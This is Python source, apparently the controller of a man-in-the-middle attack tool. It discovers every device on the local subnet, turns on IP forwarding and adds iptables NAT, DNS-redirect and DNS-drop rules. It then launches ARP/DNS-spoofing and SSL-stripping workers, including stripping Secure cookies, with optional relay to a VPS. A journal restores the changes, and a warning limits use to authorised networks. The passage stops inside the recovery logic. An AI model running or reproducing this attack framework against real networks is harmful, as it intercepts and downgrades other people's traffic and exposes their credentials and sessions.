"""Attack lifecycle controller.

States (SPEC.md §3): Preflight -> Identify -> Ready -> Running, with Waiting,
Degraded, Stopping, Stopped. Tick-driven so tests use a controlled clock;
``run()`` is the unattended loop.

Targets are always discovered: every device on the pinned local subnet,
bounded by ``discovery.max_targets``. Discovery never scans another
interface/network, never a public/internet address, and never IPv6.

Safety invariants:
  * no mutation before Preflight pins a network and Identify resolves a target;
  * a changed pinned network context initiates cleanup, never continuation;
  * dry-run performs reads only and starts no workers;
  * every attack-owned change is journalled and restored idempotently;
  * a worker restart joins the old instance first (no overlap).
"""

from __future__ import annotations

import json
import os
import pathlib
import uuid
from dataclasses import dataclass
from typing import Callable

from ..clock import Clock
from ..config import AttackConfig
from ..errors import ConfigError, DependencyError, AttackError, WorkerError
from ..net.discovery import DeviceDiscovery, DiscoveryResult, SystemDiscovery
from ..net.pinning import (
    NetworkResolution,
    NetworkResolver,
    NetworkSnapshot,
)
from ..net.probe import NetworkProbe
from ..observe import (
    ForwardingVerdict,
    ForwardingVerdictStatus,
    ObservationStore,
    PacketObservation,
    aggregate_verdicts,
)
from ..state.host import (
    DryRunHostStateAdapter,
    HostSnapshot,
    HostStateAdapter,
)
from ..state.journal import ChangeJournal, CleanupReport, ItemStatus
from ..targets import DiscoveredTargets, Target, TargetRefresh
from ..ui.reporter import Reporter
from ..workers import (
    ForwardingMaintenanceWorker,
    StopResult,
    Supervisor,
    Worker,
    WorkerHealth,
)
from .states import TERMINAL_STATES, AttackState


def default_dependency_check(config: AttackConfig, dry_run: bool) -> None:
    """Check runtime dependencies; tests inject a permissive checker."""
    if dry_run:
        return
    if os.geteuid() != 0:
        raise DependencyError(
            "the attack run must run as root to change forwarding/NAT and craft ARP"
        )
    import importlib.util
    import shutil

    if shutil.which("iptables") is None:
        raise DependencyError("iptables not found in PATH")
    if shutil.which("ip") is None:
        raise DependencyError("iproute2 'ip' not found in PATH")
    if "arp_dns" in config.workers and importlib.util.find_spec("scapy") is None:
        raise DependencyError(
            "scapy is not installed (python3 -m pip install -r attacker/requirements.txt)"
        )


@dataclass
class StatusSnapshot:
    state: AttackState
    reason: str
    mode: str
    network: NetworkSnapshot | None
    targets: tuple[Target, ...]
    observation: ForwardingVerdict | None
    retries: int
    recovery_attempts: int
    workers: list[WorkerHealth]

    @property
    def identity_ip(self) -> str | None:
        return self.targets[0].ip if self.targets else None

    @property
    def identity_age_s(self) -> float | None:
        return self.targets[0].age_s if self.targets else None

    def as_dict(self) -> dict[str, object]:
        return {
            "state": self.state.value,
            "reason": self.reason,
            "mode": self.mode,
            "network": {
                "interface": self.network.interface,
                "address": f"{self.network.address}/{self.network.prefixlen}",
                "subnet": self.network.subnet,
                "gateway": self.network.gateway,
                "link_mac": self.network.link_mac,
                "ifindex": self.network.ifindex,
                "network_id": self.network.network_id,
            }
            if self.network
            else None,
            "targets": [
                {
                    "ip": target.ip,
                    "mac": target.mac,
                    "source": target.source,
                    "age_s": target.age_s,
                }
                for target in self.targets
            ],
            "identity_ip": self.identity_ip,
            "identity_age_s": self.identity_age_s,
            "observation": {
                "status": self.observation.status.value,
                "detail": self.observation.detail,
                "last_seen_age_s": self.observation.last_seen_age_s,
                "inbound": self.observation.inbound_count,
                "forwarded": self.observation.forwarded_count,
            }
            if self.observation
            else None,
            "retries": self.retries,
            "recovery_attempts": self.recovery_attempts,
            "workers": [
                {
                    "name": health.name,
                    "ok": health.ok,
                    "alive": health.alive,
                    "detail": health.detail,
                }
                for health in self.workers
            ],
        }


class AttackController:
    def __init__(
        self,
        config: AttackConfig,
        clock: Clock,
        network_probe: NetworkProbe,
        host: HostStateAdapter,
        reporter: Reporter,
        lock,
        run_id: str | None = None,
        dependency_check: Callable[[AttackConfig, bool], None] | None = None,
        worker_factories: dict[str, Callable[[], Worker]] | None = None,
        supervisor: Supervisor | None = None,
        discovery: DeviceDiscovery | None = None,
    ) -> None:
        self.config = config
        self.clock = clock
        self.network_resolver = NetworkResolver(network_probe, config.network)
        self.discovery = discovery or SystemDiscovery(
            clock, config.discovery.max_scan_hosts
        )
        self.real_host = host
        self.host: HostStateAdapter = (
            DryRunHostStateAdapter(host) if config.dry_run else host
        )
        self.reporter = reporter
        self.lock = lock
        self.run_id = run_id or uuid.uuid4().hex[:8]
        self.dependency_check = dependency_check or default_dependency_check

        self.state = AttackState.PREFLIGHT
        self.reason = "not started"
        self.pinned: NetworkSnapshot | None = None
        self.base_snapshot: HostSnapshot | None = None
        self.network_resolution: NetworkResolution | None = None
        self.targets: DiscoveredTargets | None = None
        self.target_refresh: TargetRefresh | None = None
        self.journal = ChangeJournal(self.run_id, clock.now())
        self.observations = ObservationStore(
            own_ips=set(),
            own_macs=set(),
            max_records=config.limits.observation_max_records,
            retention_s=config.limits.observation_retention_s,
            window_s=config.limits.observation_window_s,
            correlation_window_s=config.limits.correlation_window_s,
            intercept_dns="arp_dns" in config.workers,
            intercept_http=config.lab.enable_ssl_strip,
        )
        self.observation_verdict: ForwardingVerdict | None = None
        self.target_verdicts: list[ForwardingVerdict] = []
        self.strip_upgrades = 0
        self.strip_clients: set[str] = set()
        self._worker_factories = worker_factories
        self.supervisor = supervisor or Supervisor(
            clock,
            {},
            config.limits.worker_heartbeat_timeout_s,
            restart_stop_deadline_s=config.limits.shutdown_deadline_s,
        )

        self.stop_requested = False
        self.stop_reason = ""
        self.recovery_attempts = 0
        self.recovery_exhausted = False
        self.last_failure = ""
        self.cleanup_report: CleanupReport | None = None
        self.exit_code = 0
        self._lock_held = False
        self._last_target_poll = float("-inf")
        self._last_network_check = float("-inf")
        self._last_health_check = float("-inf")
        self._last_target_status: str | None = None
        self._started_at = clock.now()
        self._status_error = ""
        self.workers_started_once = False

    # ------------------------------------------------------------------
    # public API
    # ------------------------------------------------------------------
    @property
    def mode(self) -> str:
        return "discovered"

    @property
    def attack_ip(self) -> str:
        if self.config.lab.vps_ip:
            return self.config.lab.vps_ip
        return self.pinned.address if self.pinned else ""

    def start(self) -> AttackState:
        if self.state is not AttackState.PREFLIGHT:
            return self.state
        self._preflight()
        return self.state

    def request_stop(self, reason: str) -> None:
        if not self.stop_requested:
            self.stop_requested = True
            self.stop_reason = reason
            self.reporter.event(f"stop requested: {reason}", self.state.value)

    def rearm(self) -> None:
        """Explicit operator action after retry/recovery exhaustion."""
        if self.targets is not None:
            self.targets.rearm()
        self.recovery_exhausted = False
        self.recovery_attempts = 0
        self.reporter.event("attack re-armed by operator", self.state.value)
        if self.state in (AttackState.WAITING, AttackState.DEGRADED):
            self._transition(AttackState.IDENTIFY, "re-armed; revalidating targets")

    def tick(self) -> AttackState:
        if self.state is AttackState.STOPPED:
            return self.state
        if self.stop_requested:
            return self._stop()
        now = self.clock.now()
        if self.state is AttackState.PREFLIGHT:
            return self.start()
        if self.state in (AttackState.IDENTIFY, AttackState.WAITING):
            self._tick_waiting_or_identify(now)
        elif self.state is AttackState.READY:
            self._activate(now)
        elif self.state is AttackState.RUNNING:
            self._supervise(now)
        elif self.state is AttackState.DEGRADED:
            self._recover(now)
        if self.stop_requested and self.state not in TERMINAL_STATES:
            return self._stop()
        return self.state

    def run(self) -> int:
        self.start()
        max_runtime = self.config.limits.max_runtime_s
        while self.state is not AttackState.STOPPED:
            if max_runtime and self.clock.now() - self._started_at >= max_runtime:
                self.request_stop(f"maximum runtime {max_runtime:.0f}s reached")
            try:
                self.tick()
            except Exception as exc:  # noqa: BLE001 - never abandon host changes
                self.reporter.warning(f"controller exception: {exc}", self.state.value)
                self.last_failure = f"controller exception: {exc}"
                self.request_stop("controller exception; restoring attack changes")
                self.tick()
            if self.state is AttackState.STOPPED:
                break
            self.clock.sleep(self._sleep_interval())
        return self.exit_code

    def status(self) -> StatusSnapshot:
        return StatusSnapshot(
            state=self.state,
            reason=self.reason,
            mode=self.mode,
            network=self.pinned,
            targets=self.targets.current_targets if self.targets else (),
            observation=self.observation_verdict,
            retries=self.targets.attempts if self.targets else 0,
            recovery_attempts=self.recovery_attempts,
            workers=self.supervisor.health() if self.supervisor.instances else [],
        )

    # ------------------------------------------------------------------
    # preflight
    # ------------------------------------------------------------------
    def _preflight(self) -> None:
        self.reporter.event(
            f"preflight: validating settings and dependencies "
            f"(dry_run={self.config.dry_run}, mode=discovered)",
            "Preflight",
        )
        try:
            self.config.validate()
            self.dependency_check(self.config, self.config.dry_run)
            self.lock.acquire(self.run_id)
            self._lock_held = True
        except (ConfigError, DependencyError, AttackError) as exc:
            self.reason = str(exc)
            self.last_failure = str(exc)
            self.reporter.warning(f"preflight failed: {exc}", "Preflight")
            self._transition(AttackState.STOPPED, f"preflight failed: {exc}")
            self.exit_code = 3
            return

        journal_path = pathlib.Path(self.config.paths.journal_path)
        if journal_path.exists():
            try:
                previous = ChangeJournal.load(str(journal_path))
            except (OSError, json.JSONDecodeError, KeyError, ValueError, TypeError) as exc:
                reason = (
                    f"unreadable recovery journal {journal_path}: {exc}; "
                    "refusing to start over it"
                )
                self.reporter.warning(reason, "Preflight")
                self._transition(AttackState.STOPPED, reason)
                self.exit_code = 5
                self._release_lock()
                return
            unresolved = [entry for entry in previous.entries if entry.unresolved]
            if unresolved:
                reason = (
                    f"unresolved recovery journal from run {previous.run_id}: "
                    + "; ".join(f"{e.name}: {e.status.value}" for e in unresolved)
                    + "; run 'attack.py restore' before starting again"
                )
                self.reporter.warning(reason, "Preflight")
                self._transition(AttackState.STOPPED, reason)
                self.exit_code = 5
                self._release_lock()
                return
            archive = journal_path.with_name(
                f"{journal_path.stem}.{previous.run_id}.json"
            )
            try:
                journal_path.replace(archive)
                self.reporter.event(
                    f"archived resolved previous journal to {archive.name}", "Preflight"
                )
            except OSError as exc:
                reason = f"cannot archive previous journal: {exc}"
                self._transition(AttackState.STOPPED, reason)
                self.exit_code = 5
                self._release_lock()
                return

        resolution = self.network_resolver.resolve()
        self.network_resolution = resolution
        if not resolution.pinned:
            self.reason = resolution.reason
            self.reporter.warning(
                f"network not pinned ({resolution.status.value}): {resolution.reason}; "
                "no network changes will be made",
                "Preflight",
            )
            self._transition(AttackState.WAITING, f"network not pinned: {resolution.reason}")
            self._last_network_check = self.clock.now()
            return

        self.pinned = resolution.snapshot
        assert self.pinned is not None
        self.observations.own_ips = {self.pinned.address}
        self.observations.own_macs = {self.pinned.link_mac}
        self.observations.set_local_subnet(self.pinned.subnet)
        self.reporter.event(f"pinned network: {self.pinned.describe()}", "Preflight")
        if self.pinned.ipv6_address:
            self.reporter.warning(
                f"IPv6 present on {self.pinned.interface} ({self.pinned.ipv6_address}): "
                "DNS AAAA answers will point at Kali, attacker API/strip bind dual-stack; "
                "no IPv6 NDP poisoning/forwarding is implemented, so other IPv6 traffic "
                "can bypass the IPv4 MITM",
                "Preflight",
            )
        self.reporter.warning(
            "TARGETING EVERY DEVICE on "
            f"{self.pinned.subnet} (max {self.config.discovery.max_targets}). "
            "Local local subnet only; never public/internet addresses. Use only on "
            "a network you own or are explicitly authorized to test.",
            "Preflight",
        )
        self._setup_targets(resolution)

        try:
            self.base_snapshot = self.real_host.snapshot()
            if not self.config.dry_run:
                self.reporter.event(
                    "recorded pre-attack host state "
                    f"ipv4_forwarding={self.base_snapshot.ipv4_forwarding}",
                    "Preflight",
                )
        except Exception as exc:  # noqa: BLE001 - no mutation after an unreadable state
            if self.config.dry_run:
                # Dry-run mutates nothing; a dev host without iptables/sysctl can
                # still validate config/network/targets. Real runs still fail.
                self.reporter.warning(
                    f"host state unavailable in dry-run ({exc}); assuming no settings",
                    "Preflight",
                )
                self.base_snapshot = HostSnapshot(0, {}, self.clock.now())
            else:
                self.reason = f"cannot read host state: {exc}"
                self.last_failure = self.reason
                self.reporter.warning(f"preflight failed: {self.reason}", "Preflight")
                self._transition(AttackState.STOPPED, self.reason)
                self.exit_code = 3
                self._release_lock()
                return

        self._transition(AttackState.IDENTIFY, "resolving target(s)")

    def _setup_targets(self, resolution: NetworkResolution) -> None:
        if resolution.snapshot is None:
            return
        if not isinstance(self.targets, DiscoveredTargets) or (
            self.targets.config != self.config.discovery
        ):
            self.targets = DiscoveredTargets(self.config.discovery)

    def _target_poll_interval(self) -> float:
        return self.config.discovery.scan_interval_s

    def _tick_waiting_or_identify(self, now: float) -> None:
        if self.pinned is None:
            self._retry_network(now)
            if self.pinned is None:
                self._emit_waiting_summary(now, "network")
                return
            self._transition(AttackState.IDENTIFY, "network now pinned")
        self._attempt_targets(now)

    def _retry_network(self, now: float) -> None:
        if now - self._last_network_check < self.config.network.revalidate_interval_s:
            return
        self._last_network_check = now
        resolution = self.network_resolver.resolve()
        self.network_resolution = resolution
        if resolution.pinned and resolution.snapshot is not None:
            try:
                self.base_snapshot = self.real_host.snapshot()
            except Exception as exc:  # noqa: BLE001 - no mutation without a baseline
                if not self.config.dry_run:
                    self.reason = f"cannot record pre-attack host state: {exc}"
                    self.reporter.summary(
                        self.state.value,
                        {"waiting": "host-state", "reason": self.reason},
                    )
                    return
                self.reporter.warning(
                    f"host state unavailable in dry-run ({exc}); assuming no settings",
                    self.state.value,
                )
                self.base_snapshot = HostSnapshot(0, {}, self.clock.now())
            self.pinned = resolution.snapshot
            self.observations.own_ips = {self.pinned.address}
            self.observations.own_macs = {self.pinned.link_mac}
            self.observations.set_local_subnet(self.pinned.subnet)
            self._setup_targets(resolution)
            self.reporter.event(f"pinned network: {self.pinned.describe()}", "Waiting")
            self.reporter.warning(
                "targeting every discovered device on "
                f"{self.pinned.subnet} (max {self.config.discovery.max_targets})",
                "Waiting",
            )
        else:
            self.reason = resolution.reason
            self.reporter.summary(
                self.state.value,
                {
                    "waiting": "network",
                    "reason": resolution.reason,
                    "status": resolution.status.value,
                },
            )

    def _fetch_discovery(self) -> DiscoveryResult:
        now = self.clock.now()
        if self.pinned is None:
            return DiscoveryResult((), "discovery", now, "network not pinned")
        try:
            return self.discovery.scan(self.pinned, self.config.discovery.timeout_s)
        except Exception as exc:  # noqa: BLE001 - discovery contract failure
            return DiscoveryResult(
                (),
                getattr(self.discovery, "name", "discovery"),
                now,
                f"adapter raised: {exc}",
            )

    def _refresh_targets(self, now: float) -> TargetRefresh | None:
        if self.targets is None:
            return None
        result = self._fetch_discovery()
        if self.pinned is None:
            return None
        return self.targets.refresh(result, now, self.pinned)

    def _attempt_targets(self, now: float) -> None:
        if self.targets is None:
            self._transition(AttackState.WAITING, "no pinned network for target resolution")
            return
        if now - self._last_target_poll < self._target_poll_interval():
            return
        refresh = self._refresh_targets(now)
        if refresh is None:
            return
        self.target_refresh = refresh
        self._last_target_poll = now
        changed = refresh.status is not self._last_target_status
        self._last_target_status = refresh.status
        self._report_target_changes(refresh)

        if refresh.usable:
            if self.recovery_exhausted:
                self.reason = (
                    "recovery budget exhausted; operator re-arm required "
                    "(attack.py run re-arms on SIGHUP)"
                )
                if self.state is not AttackState.WAITING:
                    self._transition(AttackState.WAITING, self.reason)
                return
            if refresh.retry_exhausted:
                self.reason = (
                    "fresh target(s) restored after retry exhaustion; operator re-arm "
                    "required before activity resumes"
                )
                if self.state is not AttackState.WAITING:
                    self._transition(AttackState.WAITING, self.reason)
                else:
                    self.reporter.summary(
                        self.state.value,
                        {"mode": self.mode, "blocked": "retry_exhausted"},
                    )
                return
            self.reason = refresh.reason
            if self.state is not AttackState.READY:
                self._transition(AttackState.READY, self.reason)
            return

        if refresh.needs_reenrollment:
            self.reason = refresh.reason
            self.reporter.warning(
                f"re-enrollment required: {refresh.reason}; no fallback device will be used",
                self.state.value,
            )
        elif refresh.retry_exhausted:
            self.reason = (
                f"{refresh.reason}; retry budget exhausted ({refresh.attempts} attempts, "
                f"limit {self.targets.retry_budget}); operator re-arm required"
            )
            self.reporter.warning(self.reason, self.state.value)
        else:
            self.reason = (
                f"{refresh.reason}; retry {refresh.attempts}/{self.targets.retry_budget}"
            )
        if self.state is not AttackState.WAITING:
            self._transition(AttackState.WAITING, self.reason)
        elif changed:
            self.reporter.event(f"targets: {refresh.reason}", self.state.value)
        self._emit_waiting_summary(now, "targets")

    def _report_target_changes(self, refresh: TargetRefresh) -> None:
        for target in refresh.removed:
            self.reporter.event(
                f"target retired: {target.ip} mac={target.mac}", self.state.value
            )
        for target in refresh.added:
            self.reporter.event(
                f"target added: {target.ip} mac={target.mac} source={target.source}",
                self.state.value,
            )
        for old, new in refresh.changed:
            self.reporter.event(
                f"target address update: {old.ip} mac={old.mac} -> {new.ip} "
                f"mac={new.mac}",
                self.state.value,
            )

    def _emit_waiting_summary(self, now: float, waiting_for: str) -> None:
        refresh = self.target_refresh
        self.reporter.summary(
            self.state.value,
            {
                "waiting_for": waiting_for,
                "mode": self.mode,
                "reason": self.reason,
                "targets": len(self.targets.current_targets) if self.targets else 0,
                "attempts": self.targets.attempts if self.targets else 0,
                "retry_budget": self.targets.retry_budget if self.targets else None,
                "exhausted": self.targets.retry_exhausted if self.targets else False,
                "reenroll": self.targets.needs_reenrollment if self.targets else False,
                "last_status": refresh.status if refresh else None,
            },
        )

    # ------------------------------------------------------------------
    # activation
    # ------------------------------------------------------------------
    def _activate(self, now: float) -> None:
        if (
            self.pinned is None
            or self.targets is None
            or not self.targets.current_targets
        ):
            self._transition(AttackState.WAITING, "targets/network lost before activation")
            return
        self._ensure_observations()
        if not self.config.dry_run:
            try:
                self._ensure_attack_changes(now)
            except Exception as exc:  # noqa: BLE001 - report, then recover/cleanup
                self._enter_degraded(f"attack change error: {exc}")
                return
            failed = [
                entry
                for entry in self.journal.entries
                if entry.status is ItemStatus.FAILED
            ]
            if failed:
                self._enter_degraded(
                    "attack change failed: "
                    + "; ".join(f"{entry.name}: {entry.reason}" for entry in failed)
                )
                return

        factories = self._worker_factories or self._build_worker_factories()
        # Keep one supervisor for the whole attack so a suspended worker cannot
        # be forgotten while a replacement is started.
        self.supervisor.factories = dict(factories)

        if self.config.dry_run:
            self.reporter.event(
                "dry-run: no workers started and no network changes made", "Ready"
            )
            self.workers_started_once = True
            self._transition(
                AttackState.RUNNING,
                "dry-run active; network and targets are resolved, mutations disabled",
            )
            return

        try:
            self.supervisor.start_all(list(self.config.workers))
        except Exception as exc:  # noqa: BLE001 - including WorkerError
            self._enter_degraded(f"worker start failed: {exc}")
            return
        self.workers_started_once = True
        unhealthy = self.supervisor.unhealthy()
        if unhealthy:
            self._enter_degraded(
                "worker unhealthy at start: "
                + "; ".join(f"{health.name}: {health.detail}" for health in unhealthy)
            )
            return
        self._transition(
            AttackState.RUNNING, "targets, network, and workers usable"
        )
        self._persist()

    def _build_worker_factories(self) -> dict[str, Callable[[], Worker]]:
        factories: dict[str, Callable[[], Worker]] = {}
        required_rules = self._required_rules()
        required_forwarding = any(
            entry.kind == "forwarding" for entry in self.journal.entries
        )
        if "forwarding" in self.config.workers:
            factories["forwarding"] = lambda: ForwardingMaintenanceWorker(
                "forwarding", self.host, required_rules, self.clock, required_forwarding
            )
        if "arp_dns" in self.config.workers:
            factories["arp_dns"] = self._make_arp_worker
        if "ssl_strip" in self.config.workers:
            factories["ssl_strip"] = self._make_ssl_strip_worker
        return factories

    def _make_arp_worker(self) -> Worker:
        from ..workers import ArpDnsParams, ArpDnsWorker

        if (
            self.pinned is None
            or self.targets is None
            or not self.targets.current_targets
        ):
            raise WorkerError(
                "cannot start ARP worker without a pinned network and target(s)"
            )
        params = ArpDnsParams(
            iface=self.pinned.interface,
            targets=tuple(
                (target.ip, target.mac) for target in self.targets.current_targets
            ),
            gateway_ip=self.pinned.gateway,
            domain=self.config.lab.domain,
            vps_ip=self.attack_ip,
            ipv6_address=self.pinned.ipv6_address,
            attacker_ip=self.pinned.address,
            subnet=self.pinned.subnet,
            arp_interval_s=self.config.lab.arp_interval_s,
        )
        return ArpDnsWorker(params, self.clock, on_observation=self._on_observation)

    def _make_ssl_strip_worker(self) -> Worker:
        from ..workers import SslStripWorker
        from ..workers.strip_engine import StripParams

        if self.pinned is None:
            raise WorkerError(
                "cannot start ssl_strip worker without a pinned network"
            )
        params = StripParams(
            listen_host="::" if self.pinned.ipv6_address else "0.0.0.0",
            listen_port=self.config.lab.ssl_strip_listen_port,
            target_host=self.config.lab.domain,
            upstream_host=self.attack_ip,
            upstream_port=self.config.lab.ssl_strip_upstream_port,
            upstream_tls=self.config.lab.ssl_strip_upstream_tls,
            verify_upstream=self.config.lab.ssl_strip_verify_upstream,
            strip_secure_cookie=self.config.lab.ssl_strip_secure_cookie,
            iface=self.pinned.interface,
        )
        return SslStripWorker(params, self.clock, on_strip=self._on_strip)

    def _required_rules(self) -> list[tuple[str, str, str]]:
        return [
            (
                entry.scope.split("/", 1)[0],
                entry.scope.split("/", 1)[1],
                entry.applied,
            )
            for entry in self.journal.entries
            if entry.kind == "rule"
            and entry.status in (ItemStatus.PASS, ItemStatus.NOT_APPLICABLE)
        ]

    def _ensure_attack_changes(self, now: float) -> None:
        if self.pinned is None:
            return
        if self.config.lab.enable_nat or self.config.lab.enable_ssl_strip:
            self._ensure_forwarding(now)
        if self.config.lab.enable_nat:
            self._ensure_rule(
                "nat",
                "POSTROUTING",
                f"-o {self.pinned.interface} -j MASQUERADE",
                now,
            )
        if self.config.lab.enable_dns_redirect:
            self._ensure_rule(
                "nat", "PREROUTING", self.config.lab.dns_redirect_spec, now
            )
        if "arp_dns" in self.config.workers and self.targets is not None:
            # Intercepted UDP/53 queries must not also reach the real resolver
            # (the spoofer answers the configured domain; non-target queries
            # are re-sent by arp_dns). Journaled and removed on cleanup.
            for target in self.targets.current_targets:
                self._ensure_rule(
                    "filter",
                    "FORWARD",
                    f"-s {target.ip}/32 -p udp -m udp --dport 53 -j DROP",
                    now,
                )
        if self.config.lab.enable_ssl_strip:
            self._ensure_rule(
                "nat",
                "PREROUTING",
                f"-p tcp -m tcp --dport {self.config.lab.ssl_strip_http_dport} "
                f"-j REDIRECT --to-ports {self.config.lab.ssl_strip_listen_port}",
                now,
            )

    def _ensure_forwarding(self, now: float) -> None:
        existing = next(
            (entry for entry in self.journal.entries if entry.kind == "forwarding"),
            None,
        )
        if existing is None:
            self.journal.apply_forwarding(self.host, 1, now)
            self._persist()
            return
        current = self.host.get_ipv4_forwarding()
        if current != existing.applied:
            self.host.set_ipv4_forwarding(int(existing.applied))
            existing.status = (
                ItemStatus.PASS
                if self.host.get_ipv4_forwarding() == existing.applied
                else ItemStatus.FAILED
            )
            existing.reason = f"re-applied attack value {existing.applied}"

    def _ensure_rule(self, table: str, chain: str, spec: str, now: float) -> None:
        from ..state.host import rule_key

        key = rule_key(spec)
        existing = next(
            (
                entry
                for entry in self.journal.entries
                if entry.kind == "rule"
                and entry.scope == f"{table}/{chain}"
                and entry.applied == key
            ),
            None,
        )
        if existing is None:
            self.journal.apply_rule(self.host, table, chain, key, now)
            self._persist()
            return
        if existing.attack_owned and key not in self.host.list_rules(table, chain):
            self.host.add_rule(table, chain, key)
            existing.status = (
                ItemStatus.PASS
                if key in self.host.list_rules(table, chain)
                else ItemStatus.FAILED
            )
            existing.reason = "re-applied attack-created rule"

    # ------------------------------------------------------------------
    # running supervision
    # ------------------------------------------------------------------
    def _supervise(self, now: float) -> None:
        if now - self._last_network_check >= self.config.network.revalidate_interval_s:
            self._last_network_check = now
            resolution = self.network_resolver.resolve()
            if (
                not resolution.pinned
                or resolution.snapshot is None
                or self.pinned is None
                or not self.pinned.same_context(resolution.snapshot)
            ):
                detail = resolution.reason or "pinned network context is no longer present"
                self.request_stop(
                    f"pinned network changed ({detail}); cleanup initiated"
                )
                return

        if now - self._last_target_poll >= self._target_poll_interval():
            refresh = self._refresh_targets(now)
            if refresh is None:
                return
            self.target_refresh = refresh
            self._last_target_poll = now
            self._report_target_changes(refresh)
            if not self._apply_running_targets(refresh, now):
                return

        if now - self._last_health_check >= max(
            1.0, self.config.limits.status_interval_s
        ):
            self._last_health_check = now
            unhealthy = self.supervisor.unhealthy()
            if unhealthy:
                self._enter_degraded(
                    "worker failure: "
                    + "; ".join(
                        f"{health.name}: {health.detail}" for health in unhealthy
                    )
                )
                return

        self.observation_verdict = self._observe(now)
        if self.observation_verdict.status is ForwardingVerdictStatus.DEGRADED:
            self._enter_degraded(
                f"observations inconsistent: {self.observation_verdict.detail}"
            )
            return

        status = self.status()
        verdict = self.observation_verdict
        target_list = ",".join(
            f"{target.ip}/{target.mac}" for target in status.targets[:4]
        )
        if len(status.targets) > 4:
            target_list += f",+{len(status.targets) - 4}"
        self.reporter.summary(
            self.state.value,
            {
                "mode": self.mode,
                "targets": len(status.targets),
                "target_list": target_list or "-",
                "identity": status.identity_ip,
                "identity_age_s": _fmt_age(status.identity_age_s),
                "observe": verdict.status.value if verdict else "idle_unverified",
                "observation_age_s": _fmt_age(
                    verdict.last_seen_age_s if verdict else None
                ),
                "inbound": verdict.inbound_count if verdict else 0,
                "forwarded": verdict.forwarded_count if verdict else 0,
                "maintenance": (
                    "dry-run"
                    if self.config.dry_run
                    else (
                        "active"
                        if status.workers and all(health.ok for health in status.workers)
                        else "inactive"
                    )
                ),
                "workers": ",".join(
                    f"{health.name}:{'ok' if health.ok else 'fail'}"
                    for health in status.workers
                )
                or ("dry-run" if self.config.dry_run else "-"),
                "retries": status.retries,
                "recovery": f"{self.recovery_attempts}/{self.config.limits.recovery_budget}",
                "ssl_strip": (
                    f"{self.strip_upgrades} upgrades/{len(self.strip_clients)} clients"
                    if self.config.lab.enable_ssl_strip
                    else None
                ),
                "failures": self.last_failure or "-",
            },
        )

    def _apply_running_targets(self, refresh: TargetRefresh, now: float) -> bool:
        if refresh.usable:
            if refresh.retry_exhausted:
                self.reason = "retry budget exhausted; re-arm required"
                self._suspend_workers("targets blocked after retry exhaustion")
                self._transition(AttackState.WAITING, self.reason)
                return False
            if refresh.added or refresh.removed or refresh.changed:
                self.reporter.event(
                    "target set changed; replacing ARP worker without overlap",
                    self.state.value,
                )
                if not self.config.dry_run:
                    try:
                        self.observations.clear()
                        # New/changed targets need their own journaled DNS-drop
                        # rule (and any missing attack rules re-applied) before
                        # restarting the ARP/DNS worker.
                        self._ensure_attack_changes(now)
                        self._restart_arp_worker()
                    except Exception as exc:  # noqa: BLE001
                        self._enter_degraded(f"target-change worker replacement failed: {exc}")
                        return False
            return True

        self._suspend_workers(f"targets unavailable: {refresh.reason}")
        self.reason = refresh.reason
        self.reporter.event(
            f"targets lost ({refresh.status}): {refresh.reason}; suspending attack activity",
            self.state.value,
        )
        self._transition(AttackState.WAITING, self.reason)
        return False

    def _restart_arp_worker(self) -> None:
        if "arp_dns" not in self.supervisor.factories:
            return
        self.supervisor.start("arp_dns")
        health = next(
            (item for item in self.supervisor.health() if item.name == "arp_dns"), None
        )
        if health is not None and not health.ok:
            raise WorkerError(health.detail)

    def _suspend_workers(self, reason: str) -> None:
        if self.config.dry_run or not self.supervisor.instances:
            return
        suspended = self.supervisor.suspend()
        if suspended:
            self.reporter.event(
                f"suspended workers {','.join(suspended)}: {reason}", self.state.value
            )

    # ------------------------------------------------------------------
    # degraded / recovery
    # ------------------------------------------------------------------
    def _enter_degraded(self, reason: str) -> None:
        if self.state is AttackState.DEGRADED:
            return
        self.last_failure = reason
        if not self.config.dry_run and self.supervisor.instances:
            stop = self.supervisor.stop_all(self.config.limits.shutdown_deadline_s)
            if stop.overlapping:
                self.last_failure += "; overlapping worker start was refused"
            if not stop.all_stopped:
                self.last_failure += f"; {stop.detail}"
        self._transition(AttackState.DEGRADED, reason)
        self.reporter.summary(
            self.state.value,
            {
                "reason": reason,
                "recovery_attempts": (
                    f"{self.recovery_attempts}/{self.config.limits.recovery_budget}"
                ),
            },
            force=True,
        )
        self._persist()

    def _recover(self, now: float) -> None:
        if self.targets is None:
            self._transition(AttackState.WAITING, "cannot recover without target state")
            return
        if self.recovery_attempts >= self.config.limits.recovery_budget:
            self.recovery_exhausted = True
            self.reason = (
                f"recovery budget exhausted ({self.recovery_attempts} attempts, "
                f"limit {self.config.limits.recovery_budget}); {self.last_failure}; "
                "operator re-arm required"
            )
            self.reporter.warning(self.reason, self.state.value)
            self._transition(AttackState.WAITING, self.reason)
            return

        resolution = self.network_resolver.resolve()
        self._last_network_check = now
        if (
            not resolution.pinned
            or resolution.snapshot is None
            or self.pinned is None
            or not self.pinned.same_context(resolution.snapshot)
        ):
            self.request_stop(
                f"network context changed during recovery ({resolution.reason}); "
                "cleanup initiated"
            )
            return

        refresh = self._refresh_targets(now)
        if refresh is None:
            return
        self.target_refresh = refresh
        self._last_target_poll = now
        self._report_target_changes(refresh)
        if not refresh.usable:
            self.reason = f"recovery blocked by targets: {refresh.reason}"
            self._transition(AttackState.WAITING, self.reason)
            return
        if refresh.retry_exhausted:
            self.reason = "retry budget exhausted; re-arm required"
            self._transition(AttackState.WAITING, self.reason)
            return

        self.recovery_attempts += 1
        self.reporter.event(
            f"recovery attempt {self.recovery_attempts}/"
            f"{self.config.limits.recovery_budget}",
            self.state.value,
        )
        try:
            self._ensure_attack_changes(now)
            failed = [
                entry
                for entry in self.journal.entries
                if entry.status is ItemStatus.FAILED
            ]
            if failed:
                raise WorkerError(
                    "attack change failed: "
                    + "; ".join(f"{entry.name}: {entry.reason}" for entry in failed)
                )
            self.supervisor.start_all(list(self.config.workers))
            unhealthy = self.supervisor.unhealthy()
            if unhealthy:
                raise WorkerError(
                    "; ".join(f"{health.name}: {health.detail}" for health in unhealthy)
                )
        except Exception as exc:  # noqa: BLE001
            self.last_failure = (
                f"recovery attempt {self.recovery_attempts} failed: {exc}"
            )
            self.reporter.warning(self.last_failure, self.state.value)
            if self.supervisor.instances:
                self.supervisor.stop_all(self.config.limits.shutdown_deadline_s)
            if self.recovery_attempts >= self.config.limits.recovery_budget:
                self.recovery_exhausted = True
                self.reason = (
                    f"{self.last_failure}; recovery budget exhausted; "
                    "operator re-arm required"
                )
                self._transition(AttackState.WAITING, self.reason)
            return
